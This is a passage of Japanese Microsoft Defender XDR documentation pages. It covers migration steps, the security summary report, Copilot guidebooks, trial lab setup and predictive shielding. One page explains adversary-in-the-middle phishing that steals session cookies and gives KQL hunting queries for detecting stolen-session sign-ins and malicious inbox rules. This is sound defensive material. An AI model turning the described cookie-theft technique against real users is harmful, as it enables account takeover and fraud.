5. **Agent 365を既に使用している場合は、リアルタイム保護ブロックルールを再定義**します。既存のAgent 365リアルタイム保護設定は、新しいポリシー エクスペリエンスに移行**しています**。 現在[ **ブロック]** に設定されているルールは、2026 年 7 月 1 日に適用を停止します。 ブロック状態を維持するため、**設定**&gt;**AI 向けセキュリティ**&gt;**ポリシーとルール**&gt;**リアルタイム保護** で再定義してください（2026 年 7 月 1 日から利用可能）。 これは Agent 365 のリアルタイム保護にのみ適用されます。Copilot Studio の Defender for Cloud Apps によるリアルタイム保護には変更ありません。
6. **Agent 365 レジストリ同期 (以前は Defender for Cloud を使用) を使用してサードパーティのクラウド エージェントを接続**する - [Microsoft 365 エージェント レジストリ (プレビュー) でレジストリ同期](https://learn.microsoft.com/ja-jp/microsoft-agent-365/admin/agent-registry)を構成し、Microsoft Defender for Cloud コネクタを使用して以前に検出されたサード パーティのクラウド エージェントの検出を続行します。
7. **アラート ワークフローの移行** - 2026 年 7 月 1 日までに、レガシ アラートを使用するすべての監視または応答ワークフローを置き換えに移動します。

    - リアルタイム保護ルール アラート (監査モードとブロック モード) は、Advanced Hunting の `BehaviorInfo` テーブルに移動します。 従来のアラートの代わりに、 [動作](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-behaviorinfo-table) に対するカスタム検出、ハンティング クエリ、ダウンストリーム自動化を構築します。
    - 脅威検出アラートは、監視ログMicrosoft Agent 365に移動します (ライセンス プロビジョニング時に自動有効)。
8. **関係者に変更を伝える** - セキュリティ運用、IT、コンプライアンスの利害関係者 (特に、リアルタイムの保護ブロック、検出アラート、または Foundry エージェントの可視性に依存するすべてのユーザー) に、2026 年 7 月 1 日にどの Defender エクスペリエンスが移動、変更、または削除されるかについて通知します。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-summary-report"} -->
## 統合セキュリティの概要を使用してセキュリティへの影響を視覚化する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-summary-report
- Summary: Microsoft Defender ポータルで統合セキュリティの概要を使用して、セキュリティへの影響と実績を視覚化する方法について説明します。

セキュリティ オペレーション センター (SOC) チームは、統合セキュリティの概要を使用して、セキュリティの実績とMicrosoft Defenderの影響を簡単に紹介できます。 Microsoft Defender ポータルで概要をすぐに利用できるため、SOC チームがセキュリティ レポートを生成するプロセスが合理化され、通常、さまざまなソースからデータを収集し、対象ユーザーに合わせたレポートを作成するのに費やす時間を節約できます。 SOCチームは統合されたセキュリティ概要を使って、ステークホルダーにパフォーマンスや成果を容易に伝えることができます。

統合セキュリティの概要では、次の情報が強調表示されています。

- **ポスチャ**: 組織のポスチャには、[Microsoft セキュア スコア](https://learn.microsoft.com/ja-jp/defender-xdr/microsoft-secure-score) のデータ、ランサムウェア対策やフィッシング防止に関する脅威保護情報、Microsoft Defender 脆弱性の管理 に基づく [エクスポージャー スコア](https://learn.microsoft.com/ja-jp/defender-vulnerability-management/tvm-exposure-score)、および Microsoft Defender for Endpoint にオンボードされているデバイスの数が含まれます[Image: セキュリティ概要レポートの [ポスチャ] セクションのスクリーンショット]
- **検出**:このセクションには [、インシデントとアラートの概要](https://learn.microsoft.com/ja-jp/defender-xdr/incidents-overview)、インシデントに統合されたアラート数、インシデントにまとめられたアラート数、アクティブ検出ルールおよびそれらのルールによって生成される対応アクションに関する情報 [Image: が含まれています。セキュリティサマリーレポートの検出セクションのスクリーンショット]
- **保護**:このセクションのカードには、Microsoftの自動調査および対応機能のデータが含まれます。例えば、[自動攻撃妨害](https://learn.microsoft.com/ja-jp/defender-xdr/automatic-attack-disruption)の総数、妨害事例の一覧、Microsoft Defender Antivirusによってブロックされた悪意のある活動の数、ブロックされた悪意のあるメールやURLの数などです[Image: セキュリティ概要レポート内の保護セクションのスクリーンショット]
- **調査と対応**:このセクションには、アクティブおよび解決済みのアラートやインシデント数、各インシデントのステータスと影響を受けた資産数を含むトップ10の重大インシデント、影響を受けた資産に対して[Microsoft Defenderで行われた自動調査・対応](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-autoir)数、悪意のあるファイルが自動的に特定・抽出[されたメールメッセージの数が含まれますMicrosoft Defender for Office 365 ゼロアワー自動パージ(ZAP)](https://learn.microsoft.com/ja-jp/defender-office-365/zero-hour-auto-purge)セキュリティ[Image: サマリーレポート内の調査および対応セクションのスクリーンショット]
- **Copilotによる調査と対応**:このセクションには、[Copilot in Defenderでのファイル分析](https://learn.microsoft.com/ja-jp/defender-xdr/copilot-in-defender-file-analysis)および[Copilot in Defenderでのスクリプト分析](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-script-analysis)の件数が含まれます。Microsoft Copilot in Defender使用されました。 [Image: セキュリティ概要レポートの Copilot セクションのスクリーンショット]

SOC チームは、統合セキュリティの概要を使用して、日常業務の影響を強調できます。 また、Microsoftの自動化された行動が、攻撃が広範囲に及ぶ前に自動攻撃妨害などの機能を通じて組織の効率的な保護にどのように影響しているかを強調できます。

### 前提条件

重要

統合セキュリティの概要のデータは、organizationに存在する Microsoft のセキュリティ製品とサービスに基づいています。 データは、ユーザーがアクセスをプロビジョニングした Microsoft 製品にのみ制限されます。 たとえば、organizationにOffice 365のMicrosoft Defender for EndpointとMicrosoft Defenderがある場合、概要にはこれら 2 つの製品からのデータのみが表示されます。

統合セキュリティの概要を表示するには、ユーザーに次のアクセス許可が必要です。

- セキュリティ データの基本 (読み取り)
- 脆弱性管理（閲覧）

さらに、ユーザーには、organization内のすべてのデバイスを表示するためのアクセス許可が必要です。

### 統合セキュリティの概要を表示する

統合セキュリティの概要にアクセスして共有するには、次の手順に従います。

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. ナビゲーションで、[レポート] を選択 **します**。 [全般] で、[ **統合セキュリティの概要**] を選択します。
3. レポート ページでは、既定で過去 90 日間のデータが自動的に生成されます。 必要に応じて、過去 30 日間を表示するようにデータを調整できます。 [Image: セキュリティ概要レポートのレポート データ期間オプションを強調表示しているスクリーンショット]
4. 概要が生成されたら、各セクションの各カードの詳細をチェックできます。
    ヒント

    カードのタイトルを選択して、そのカードについて詳しく知ることができます。 タイトルを選択すると、そのカードの機能や指標に関するMicrosoftのドキュメントページが開きます。
5. 概要は PDF または CSV ファイルとしてエクスポートできます。 エクスポートするには、ページの右上隅にあるドロップダウン メニューを選択し、形式を選択します。 [Image: セキュリティ概要レポートのエクスポート オプションを強調表示しているスクリーンショット]
6. 概要を PDF としてエクスポートする場合は、任意のロゴを追加してカスタマイズするオプションを使用できます。 [ **ロゴのアップロード]** を選択して、PDF にロゴを追加します。 それ以外の場合は、[ **PDF の生成** ] を選択して、PDF ファイルへの概要のエクスポートを続行できます。 [Image: [PDF にエクスポート] ダイアログ ボックスのスクリーンショット]
7. 概要を CSV ファイルとしてエクスポートすると、ファイルは自動的に *統合セキュリティ summary\_{エクスポート日時}.csv*としてデバイスに保存されます。 ファイルには、カード名、カードのフィールド名、フィールドの値の 3 つの列が含まれています。 例を次に示します。 [Image: セキュリティ概要レポートの CSV 出力のスクリーンショット]
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-upload-guide"} -->
## 組織向けに Copilot をカスタマイズする - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-upload-guide
- Summary: ガイド付き応答の推奨事項を強化するために、organizationの特定のガイドラインをMicrosoft Security Copilotにアップロードする方法について説明します。

[Microsoft Defender](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot) ポータルのMicrosoft Security Copilotは、インシデントの解決に対応チームをサポートするためのガイド付き応答を提供します。 Defender の Copilot は、AI と機械学習を使用してインシデントをコンテキスト化し、以前の調査から学習して適切な対応アクションを生成します。

このガイドでは、ガイド付き応答の推奨事項を改善するために、organizationの特定のガイドラインをMicrosoft Security Copilotにアップロードする方法について説明します。

### 前提条件

- ファイルをアップロード、承認、または削除するには、少なくともセキュリティ管理者である必要があります。 セキュリティオペレーターはガイドブックを確認できますが、管理することはできません。
- organization固有のガイドラインは、サポートされている形式 (PDF、DOCX、TXT) で、最大ファイル サイズの制限である 3 MB を超えないようにする必要があります。

### 組織のガイドブックを使用して Copilot のガイド付き応答をカスタマイズする手順

Copilot 設定からガイドブックをアップロードします。 次の 2 つの方法のいずれかでアクセスできます。

- Microsoft Defender ポータルから、**System**&gt;**Settings**&gt;**Copilot in Defender**&gt;**カスタム ガイドブック** を選択します。

    [Image: 設定からカスタム ガイドブックを追加するスクリーンショット。]
- インシデント内の [Copilot タスク] ウィンドウで、[ **独自のガイドブックからタスクを作成** する] に移動し、[ **Copilot 設定を開く**] を選択します。

    [Image: タスク ウィンドウから Copilot 設定を開くスクリーンショット。]

その後、以下の手順を実行します。

1. [ **新しいガイドブックの追加] を選択します**。
2. [ **ファイルのアップロード] を選択します**。
3. ファイルの場所を参照し、ファイルを選択し、[ **生成**] を選択します。
4. ファイルがアップロードされたら、[ **保留中のレビュー** ] タブに移動します。

    [Image: アップロードされたガイドブックの [保留中のレビュー] タブのスクリーンショット。]
5. [保留中のレビュー] タブには、アップロードされたガイドブックに基づく新しい推奨事項が表示されます。 ファイルが組織の基準を満たしていることを確認してください。 ガイドブックの名前を選択し、推奨される生成タスクを確認します。
6. ガイドブックが基準を満たしている場合は、[ **承認してアクティブ化** ] を選択して、ガイド付き応答で使用できるようにします。 標準を満たしていない場合は、[削除] を選択して削除 **します** 。

    [Image: アップロードされたガイドブックの [承認とアクティブ化] ボタンのスクリーンショット。]
7. [ **ガイドブック] タブ** で、ガイドブックがアクティブとして表示されていることを確認します。後で非アクティブ化するには、ガイドブックを選択し、[ **非アクティブ化**] を選択します。

    [Image: アクティブなガイドブック タブのスクリーンショット。]

Copilot は、Microsoft が提供する既定のガイドブックよりも、organizationのカスタム ガイドブックに優先順位を付けます。 複数のガイドブックが関連する場合、Copilot はインシデント コンテキストに最も一致するものを使用します。

[Image: カスタム ガイドブックに基づいて提案された応答のスクリーンショット。]

organizationのガイドブックから生成されたガイド付き回答の有効性に関するフィードバックを提供する機会があります。 このフィードバックは、将来の推奨事項を改善するのに役立ちます。

[Image: ガイド付き応答のフィードバック ウィンドウのスクリーンショット。]

### 効果的なガイドブックを作成するためのベスト プラクティス

Microsoft 独自のインシデント対応プレイブックの例については、「 [インシデント対応プレイブック](https://learn.microsoft.com/ja-jp/security/operations/incident-response-playbooks)」を参照してください。

組織のガイド ブックを作成するには、 [まず SOP テンプレート (侵害された ID) から](https://learn.microsoft.com/ja-jp/defender-xdr/sop-documentation-template)始めます。

組織のガイドブックを作成する際は、ガイドブックがテキストしか読み取れないことに留意してください。 画像、グラフ、またはテキストの抽出を妨げる可能性のある複雑な書式設定は使用しないでください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/session-cookie-theft-alert"} -->
## セッション Cookie 盗難アラートの重大度評価 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/session-cookie-theft-alert
- Summary: セッション Cookie の盗難アラートを True Positive (TP) または False Positive (FP) として確認、管理、および評価し、TP がある場合は、攻撃を修復し、それが原因で発生するセキュリティ リスクを軽減するための推奨されるアクションを実行します。

**適用対象:**

- Microsoft Defender XDR

この記事には、Microsoft Defenderにおけるセッションクッキー盗難アラートのアラートグレーディングに関する情報が含まれています。

- **盗まれたセッション Cookie が使用されました**
- **AiTM 関連のフィッシング ページからの認証要求**

脅威アクターは、革新的な方法を使用して、ターゲット環境に侵入します。 この種の攻撃は、敵対者インザミドル攻撃からインスピレーションを得て、悪意のあるアクションを実行するためにフィッシングを使用して資格情報やサインイン セッションを盗みます。 BEC キャンペーンは優れた例です。

この攻撃は、中間 (フィッシング) サイトを設定することで機能し、攻撃者が偽装している正当な Web サイトとユーザー間のプロキシ接続として効果的に機能します。 仲介 (プロキシ) として機能することで、攻撃者はターゲットのパスワードとセッション Cookie を盗むことができます。 そのため、攻撃者はユーザーの代わりに認証を行っているので、正当なセッションに対して認証を行うことができます。

このプレイブックは、Cookie 窃取を目的とした AiTM（adversary-in-the-middle）型攻撃を示唆する不審な挙動が確認されたケースの調査に役立ちます。 このプレイブックは、セキュリティ オペレーション センター (SOC) や IT 管理者などのセキュリティ チームが、アラートを True Positive (TP) または False Positive (FP) として確認、管理、評価するのに役立ちます。TP の場合は、攻撃を修復し、それが原因で発生するセキュリティ リスクを軽減するために推奨されるアクションを実行します。

このプレイブックを使用した結果は次のとおりです。

- AiTM に関連付けられているアラートは、悪意のある (TP) または問題のない (FP) アクティビティとして識別されています。
- 警告が悪意と判明した場合、攻撃の是正に必要な措置を講じたことを意味します。

### セッション Cookie 盗難アラートの調査手順

セッションクッキー盗難アラートに対して、以下の調査手順を実行してください:

1. 影響を受けるユーザーが他のセキュリティ アラートをトリガーしたかどうかを調査します。

    - サインイン `[AadSignInEventsBeta or IdentityLogonEvents]`の地理的な場所の異常に基づくアラートに焦点を当てます。
    - セッション ID 情報の `[AadSignInEventsBeta]`を確認して、関連するサインイン イベントを調査します。
        - 特定された (盗まれた) セッション ID に関連付けられているイベントを探して、盗まれた Cookie `[CloudAppEvents]`を使用して実行されたアクティビティをトレースします。
        - 地理的位置が異なるサインイン アクティビティの間の時間差を探します。 場所が異なる同じアカウントに対して複数のセッションを使用することはできません (セッションが盗まれる可能性があることを示します)。
    - 企業ホストからアカウントに対して生成されたアラートを確認します。
        - アカウントが侵害された場合、攻撃を示す侵害の前にアラートが発生する可能性があります (たとえば、SmartScreen アラート `[NetworkConnectionEvents]`)。
2. 疑わしい動作を調査します。

    - ISP/Country/City などのユーザーの一般的でないプロパティなど、不審なパターン `[CloudAppEvents]` 特定するための異常なパターンを示すイベントを探します。
    - サインイン試行 [成功/失敗] から新しいサービスまたは以前に使用されていないサービスへのアクセス、メール アクセス アクティビティの増加、Azure リソース使用率の変更など、新しいアクティビティまたは以前に目に見えないアクティビティを示すイベントを探します。
    - 以下を起点として、お使いの環境での最近の変更を確認してください:
        - Office 365 アプリケーション (Exchange オンラインアクセス許可の変更、メールの自動転送、リダイレクトなど)
        - PowerApps (PowerAutomate を使用した自動データ転送の構成など)
        - Azure 環境 (たとえば、Azure portal でのサブスクリプションの変更など)
        - SharePoint Online (複数のサイトへのアクセス、または資格情報や財務諸表などの機密性の高いコンテンツを含むファイルへのアクセスなど)
    - 影響を受けるユーザーに対して、短時間で複数のプラットフォーム (EXO、SPO、Azureなど) で観察される操作を検査します。
        - たとえば、メールの読み取り/送信操作とAzureリソースの割り当て/変更 (新しいマシンのプロビジョニングまたはMicrosoft Entra IDへの追加) の監査イベントのタイムラインは、互いに一致しません。
3. 後続攻撃の可能性を調査します。 AiTM 攻撃は通常、エンドゲームではなく、手段間の攻撃であるため、影響を受けるアカウントに続く他の攻撃がないか環境を調べます。

    - たとえば、BEC ケースを調べることです
        - アラートされたユーザー アカウント メールボックス `[CloudAppEvents]`に表示される検索アクティビティを探します。
            - メールボックス内の検索アクティビティでは、疑わしい財務詐欺 (請求書、支払いなど) でキーワードが観察される可能性があります。
            - また、メールを移動したり既読にしたりすることを目的として作成された受信トレイのルールも確認してください (たとえば、(New-InboxRule、UpdateInboxRules、Set-InboxRule) における ActionType と、RawEventData の has\_all (MarkAsRead、MoveToFolder、Archive) などの条件に合致するもの)。
    - 複数のメールが同じ URL で送信されるメール フロー イベント [EmailEvents & EmailUrlInfo on NetworkMessageId] を探します。
        - 続いて、メールボックス アカウント `[CloudAppEvents]` において、メールの削除 (ActivityType が Trash または Delete) の増加や大量削除が見られないかを確認してください。
        - 照合動作は、非常に疑わしいと見なされる可能性があります。
    - Office 365メールのクリック イベント`[DeviceEvents on AccountName|AccountUpn]`に一致する URL イベントのデバイス イベントを調べます。
        - クリック ソースのイベント (たとえば、同じ URL の異なる IP アドレス) と一致すると、悪意のある動作が示される可能性があります。

### 高度なハンティング クエリ

[Advanced Hunting Overview](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-overview) は、クエリベースの脅威ハンティングツールで、ネットワーク内のイベントを検査し、脅威指標を特定できます。

これらのクエリを実行する前に、次の表にアクセスできることを確認してください。

- AadSignInEventsBeta - ユーザーのサインイン情報が含まれています。
- IdentityLogonEvents - ユーザーのサインイン情報が含まれています。
- CloudAppEvents - ユーザー アクティビティの監査ログが含まれています。
- EmailEvents - メール フロー/トラフィック情報が含まれます。
- EmailUrlInfo - 電子メールに含まれる URL 情報が含まれます。
- UrlClickEvents - 電子メールでクリックされた URL の URL クリック ログが含まれています。
- DeviceEvents - デバイス アクティビティ監査イベントが含まれます。

疑わしいサインイン動作を特定するには、次のクエリを使用します。

```kusto
let OfficeHomeSessionIds = 
AADSignInEventsBeta
| where Timestamp > ago(1d)
| where ErrorCode == 0
| where ApplicationId == "4765445b-32c6-49b0-83e6-1d93765276ca" //OfficeHome application 
| where ClientAppUsed == "Browser" 
| where LogonType has "interactiveUser" 
| summarize arg_min(Timestamp, Country) by SessionId;
AADSignInEventsBeta
| where Timestamp > ago(1d)
| where ApplicationId != "4765445b-32c6-49b0-83e6-1d93765276ca"
| where ClientAppUsed == "Browser" 
| project OtherTimestamp = Timestamp, Application, ApplicationId, AccountObjectId, AccountDisplayName, OtherCountry = Country, SessionId
| join OfficeHomeSessionIds on SessionId
| where OtherTimestamp > Timestamp and OtherCountry != Country
```

一般的でない国/地域を特定するには、次のクエリを使用します。

```kusto
AADSignInEventsBeta 
| where Timestamp > ago(7d) 
| where ApplicationId == "4765445b-32c6-49b0-83e6-1d93765276ca" //OfficeHome application 
| where ClientAppUsed == "Browser" 
| where LogonType has "interactiveUser" 
| summarize Countries = make_set(Country) by AccountObjectId, AccountDisplayName
```

疑わしいサインイン セッション中に作成された新しい電子メール受信トレイ ルールを検索するには、次のクエリを使用します。 このクエリでは、まず、Microsoft Entra ID "Anomalous Token" アラートに関連付けられている疑わしいセッション ID を識別し、次に、それらのセッション中に受信トレイ ルールが作成されたかどうかを確認します。

```kusto
//Find suspicious tokens tagged by AAD "Anomalous Token" alert
let suspiciousSessionIds = materialize(
AlertInfo
| where Timestamp > ago(7d)
| where Title == "Anomalous Token"
| join (AlertEvidence | where Timestamp > ago(7d) | where EntityType == "CloudLogonSession") on AlertId
| project sessionId = todynamic(AdditionalFields).SessionId);
//Find Inbox rules created during a session that used the anomalous token
let hasSuspiciousSessionIds = isnotempty(toscalar(suspiciousSessionIds));
CloudAppEvents
| where hasSuspiciousSessionIds
| where Timestamp > ago(21d)
| where ActionType == "New-InboxRule"
| where RawEventData.SessionId in (suspiciousSessionIds)
```

### 推奨処理

アラート アクティビティが悪意があると判断したら、それらのアラートを True Positive (TP) として分類し、次のアクションを実行します。

- ユーザーのアカウント資格情報をリセットします。 また、侵害されたアカウントのトークンを無効または取り消します。
- 見つかった成果物が電子メールに関連している場合は、Sender IP アドレスと Sender ドメインに基づいてブロックを構成します。
    - タイポスクワッティングされたドメインは、ドメイン自体がまったく別であるため DMARC、DKIM、SPF の検証を通過する場合もあれば、"null" を返す場合もあります（おそらく脅威アクターによって設定されていないためです）。
- 調査中に悪意があると特定された URL または IP アドレス (ネットワーク保護プラットフォーム上) をブロックします。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/setup-m365deval"} -->
## Microsoft Defender XDR試用版ラボまたはパイロット環境を設定する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/setup-m365deval
- Summary: Microsoft Defenderポータル内に専用のMicrosoft Defender XDRトライアルラボまたはパイロット環境を設定し、テナントプロビジョニングや非本番評価のためのサブスクリプションアクティベーションも含めます。

**適用対象:**

- Microsoft Defender XDR

この記事では、専用のラボ環境を設定する方法について説明します。 本番環境でのトライアル設定に関する情報は、新しい[「パイロットおよびデプロイメント」Microsoft Defender](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-overview)ガイドをご覧ください。

重要

Microsoft では、アクセス許可が可能な限りで少ないロールを使用することをお勧めします。 これにより、組織のセキュリティが向上します。 グローバル管理者は高い特権を持つロールであり、既存のロールを使用できない場合の緊急時に限定する必要があります。

### Microsoft 365 E5 試用版テナントを作成する

Microsoft 365 E5試用版テナントを作成するには、次の手順を実行します。

注:

既存の Microsoft 365 または Microsoft Entra サブスクリプションがある場合は、Microsoft 365 E5試用版テナントの作成手順をスキップできます。

1. [Microsoft 365 E5製品ポータル](https://www.microsoft.com/microsoft-365/business/office-365-enterprise-e5-business-software?activetab=pivot%3aoverviewtab)に移動し、[**無料試用版**] を選択します。
2. メール アドレス (個人または会社) を入力して、試用版の登録を完了します。 [ **アカウントの設定] を選択します**。
3. 名、姓、勤務先電話番号、会社名、会社名、国または地域を入力します。

    注:

    ここで設定した国またはリージョンによって、Microsoft 365 がホストされるデータ センターリージョンが決まります。
4. テキスト メッセージまたは通話を使用して、確認設定を選択します。 [ **確認コードの送信] を選択します**。
5. テナントのカスタム ドメイン名を設定し、[ **次へ**] を選択します。
6. テナントのグローバル管理者である最初の ID を設定します。 **[名前] と [パスワード]** を入力**します**。 [ **サインアップ] を選択します**。
7. [**セットアップに移動] を**選択して、Microsoft 365 E5試用版テナントのプロビジョニングを完了します。
8. 企業ドメインを Microsoft 365 テナントに接続します。 [省略可能][ **既に所有しているドメインの接続** ] を選択し、ドメイン名を入力します。 **[次へ]** を選択します。
9. TXT レコードまたは MX レコードを追加して、ドメインの所有権を検証します。 TXT または MX レコードをドメインに追加したら、[確認] を選択 **します**。
10. [任意] お使いのテナント用にユーザー アカウントをさらに作成します。 [ **次へ**] をクリックすると、この手順をスキップできます。
11. [省略可能]Office アプリをダウンロードします。 [ **次へ** ] を選択して、この手順をスキップします。
12. [省略可能]電子メール メッセージを移行します。 この手順は、[ **次へ**] を選択してスキップできます。
13. [オンライン サービス] を選択します。 [ **Exchange** ] を選択し、[ **次へ**] を選択します。
14. MX、CNAME、TXT レコードをドメインに追加します。 完了したら、[確認] を選択 **します**。

おめでとうございます! Microsoft 365 テナントのプロビジョニングが完了しました。

### Microsoft 365 試用版サブスクリプションを有効にする

Microsoft 365試用版サブスクリプションを有効にするには、次の手順を実行します。

注:

試用版にサインアップすると、1 か月間使用するユーザー ライセンスが 25 個提供されます。 詳細については、「 [Microsoft 365 サブスクリプションを試すか購入](https://learn.microsoft.com/ja-jp/microsoft-365/commerce/try-or-buy-microsoft-365) する」を参照してください。

1. [Microsoft 365 管理 センター](https://admin.microsoft.com/)から [**課金**] を選択し、[**サービスの購入**] に移動します。
2. **[Microsoft 365 E5**] を選択し、[**無料試用版の開始**] を選択します。
3. テキスト メッセージまたは通話を使用して、確認設定を選択します。 決定したら、電話番号を入力し、選択内容に応じて **[テキスト入力** ] または [ **通話** ] を選択します。
4. 確認コードを入力し、[ **無料試用版の開始**] を選択します。
5. [**今すぐ試す**] を選択して、Microsoft 365 E5試用版を確認します。
6. **Microsoft 365 管理 センター**&gt;**Users**&gt;**Active ユーザー**に移動します。 ユーザー アカウントを選択し、[**製品ライセンスの管理**] を選択し、Microsoft 365 E5 ライセンスを割り当てます。 その後、**[保存]** を選択します。
7. もう一度グローバル管理者アカウントを選択し、[ **ユーザー名の管理**] を選択します。
8. [オプション] テナントのセットアップ時に独自のドメインを接続したかどうかに応じて、ドメインを *onmicrosoft.com* から独自のドメインに変更できます。 **[変更の保存]** を選択します。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/shield-predict-threats"} -->
## Microsoft Defenderでの予測シールド - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/shield-predict-threats
- Summary: 予測シールドは、リスクを動的に推論し、攻撃者の進行を予測し、環境を強化します。

予測シールドは、継続的な攻撃の一環として脅威を予測し軽減するために設計された先制的な防御戦略です。 予測シールドにより、Microsoft Defender自律保護スタックが拡張され、プロアクティブな対策を使用して自動攻撃中断機能が強化されます。

この記事では、その機能とセキュリティ体制を強化する方法を理解できるように、予測シールドの概要について説明します。

予測シールドのしくみ、または[Microsoft Defenderで予測シールドを管理する](https://learn.microsoft.com/ja-jp/defender-xdr/shield-predict-threats-manage)方法について説明します。

### 予測シールドが重要な理由

一般的な攻撃では、悪意のあるアクティビティが検出された後に防御者が反応しますが、攻撃者は高速に移動します。 侵害されたデバイスが特定される頃には、横移動やデータ流出が既に進行中である可能性があります。 予測シールドは、攻撃者が次のターゲットに到達する前に、攻撃中に行動することでバランスを変えます。

**予測的シールドが重要になるとき:**

- 環境内でアクティブな攻撃が検出されます (たとえば、侵害されたデバイスや資格情報)。
- Defender は、露出データ、攻撃者の動作パターン、組織のトポロジに基づいて、ターゲットとなる可能性が高い他の資産を識別します。
- 攻撃者がこれらの資産に到達するのを待つ代わりに、予測シールドでは、攻撃パスを遮断するために、危険なユーザー アカウントの格納、GPO 設定の強化、セーフブートの強制など、ターゲットの制限が事前に適用されます。

例えば、Defender が Windows デバイスが資格情報盗難のリスクがあると予測した場合、[リモートレジストリ強化](https://learn.microsoft.com/ja-jp/defender-endpoint/respond-machine-alerts#remote-registry-hardening)はローカルレジストリ操作を制限せずにそのデバイスでのリモートレジストリ保存処理をブロックできます。

これは、セキュリティ チームが重要な応答時間を得ることを意味します。 Defender は、影響を受ける可能性のあるすべての資産を手動で分離するために競争するのではなく、アナリストの調査中に攻撃者のオプションを自律的に絞り込みます。

### 自動攻撃の中断で予測シールドがどのように拡張されるか

進化する脅威環境によって不均衡が生じます。防御者はすべての資産をセキュリティで保護する必要があり、攻撃者は 1 つの開口部しか必要となりません。 従来の防御は反応的であり、悪意のあるアクティビティが開始された後に対応します。 このアプローチでは、防御側は攻撃者を後追いする後手の対応を強いられます。攻撃者は多くの場合、あまりに素早く、あるいは巧妙に行動するため、リアルタイムで検出するのが困難です。 一部の攻撃者の動作を完全にブロックする必要がある一方で、静的防止によって生産性が中断され、運用オーバーヘッドが増加します。

これらの課題に対処するために、予測シールドは Defender の自律保護スタックを強化し、攻撃の [中断](https://learn.microsoft.com/ja-jp/defender-xdr/automatic-attack-disruption) を拡大して攻撃中のプロアクティブな対策を含め、リスクを予測し、必要な場合にのみターゲット保護を適用します。

このプロアクティブ なアプローチは、反応性追跡を減らし、運用上の負担を最小限に抑え、使いやすさを維持し、攻撃者が前進する前に環境を保護します。

攻撃の中断は侵害された資産を識別して含みますが、予測シールドは潜在的な攻撃の進行を予測し、脆弱な資産またはパスを事前に制限します。 たとえば、自動攻撃の中断によって侵害されたデバイスが分離されますが、予測シールドによって、危険なデバイスの機密データへのアクセスが事前に制限される可能性があります。

予測シールドは同じ自律保護スタックの一部であるため、攻撃の中断に関して説明されている信頼度と AI モデルの原則は、予測シールドにも適用されます。 詳細については、「 [Defender が自動アクションの信頼を確立する方法](https://learn.microsoft.com/ja-jp/defender-xdr/automatic-attack-disruption#how-defender-establishes-confidence-for-automatic-action) 」と「 [攻撃の中断で AI を使用する方法](https://learn.microsoft.com/ja-jp/defender-xdr/automatic-attack-disruption#how-attack-disruption-uses-ai)」を参照してください。

### 予測シールドのしくみ

予測シールドでは、予測分析とリアルタイム分析情報を使用して、新たなリスクを動的に特定し、ターゲット保護を適用します。

予測シールドでは、ポスチャ、アクティビティ、シナリオ のコンテキストを統合して、潜在的な攻撃パスとターゲットを特定したり、重要な資産を選択的に強化したり、攻撃パスをジャスト イン タイムで制約したりできます。

このアプローチにより、運用上のオーバーヘッドが最小限に抑えられます。これにより、セキュリティ チームは対応する時間を増やします。 たとえば、予測シールドを使用すると、危険にさらされているデバイスの機密データへのアクセスを動的に制限できるため、環境全体にわたる広範な制限の必要性が軽減されます。

予測シールドは、次の 2 つの柱に依存します。

- **予測**
    - 脅威インテリジェンス、攻撃者の行動、過去のインシデント、組織の露出を分析する必要があります。
    - Defender はこの予測データを使用して、新たなリスクを特定し、攻撃の進行の可能性を把握し、妥協のない資産に対するリスクを推測します。
- **強制適用** は、潜在的な攻撃経路をリアルタイムで遮断するための予防的な保護策を適用します。

このデュアル アプローチにより、保護が正確かつタイムリーに行われます。

#### 予測ロジック

予測により、組織はリスクのある資産を特定し、カスタマイズされた保護をリアルタイムで適用できます。 予測では、静的防止ではなく新たなリスクに焦点を当て、運用上の摩擦を最小限に抑え、必要に応じてセキュリティ対策を正確に適用します。 たとえば、特定の攻撃者ツールが検出された場合、予測シールドは、過去の攻撃パターンに基づいて次の可能性の高いターゲットを推論できます。

Defender では、複数の分析情報レイヤーを使用して、正確な予測を行います。

- 脅威インテリジェンスは、観察されたアクティビティを既知の攻撃者のツールと戦術に合わせて調整します。
- 過去のインシデントからの学習は、統計パターンを認識し、最も可能性の高い次の手順を推定するために使用されます。
- 組織の公開データは、環境がどのように構造化されているか、どの資産と ID が接続されているか、これらの ID に与えるアクセス許可、脆弱性や構成の誤り、およびリスクがそれらの全体に伝達される方法をマップするために使用されます。

これらの分析情報を組み合わせることで、環境とそのリスクを動的に理解できます。

##### カスタム脆弱性の Shield（プレビュー）

[カスタム脆弱性ルールにより](https://learn.microsoft.com/ja-jp/defender-xdr/create-custom-vulnerability-rules)、Defenderが追跡しない組織固有の脆弱なアプリケーションや資産(CVEなしの脆弱性も含む)を特定できます。 シールドロジックは、これらのカスタム脆弱性と Defender が追跡する CVE を併せて考慮します。

#### グラフベースのロジック

グラフベースの予測ロジックは、侵害前システムと侵害後システムの間のギャップを埋め、組織トポロジ全体の攻撃者アクティビティの統合ビューを提供します。 この統合ビューには、organizationの資産、接続、脆弱性が含まれます。 グラフベースのロジックは、ライブ アクティビティ データと環境の構造マップを組み合わせたものです。

この統合により、Defender は最も重要な脆弱性に基づいて保護を動的に調整し、防御のリアルタイムの優先順位付けを可能にし、重要な資産に到達する前に攻撃者を停止することができます。

このプロセスには、次の 3 つの重要なステージが含まれます。

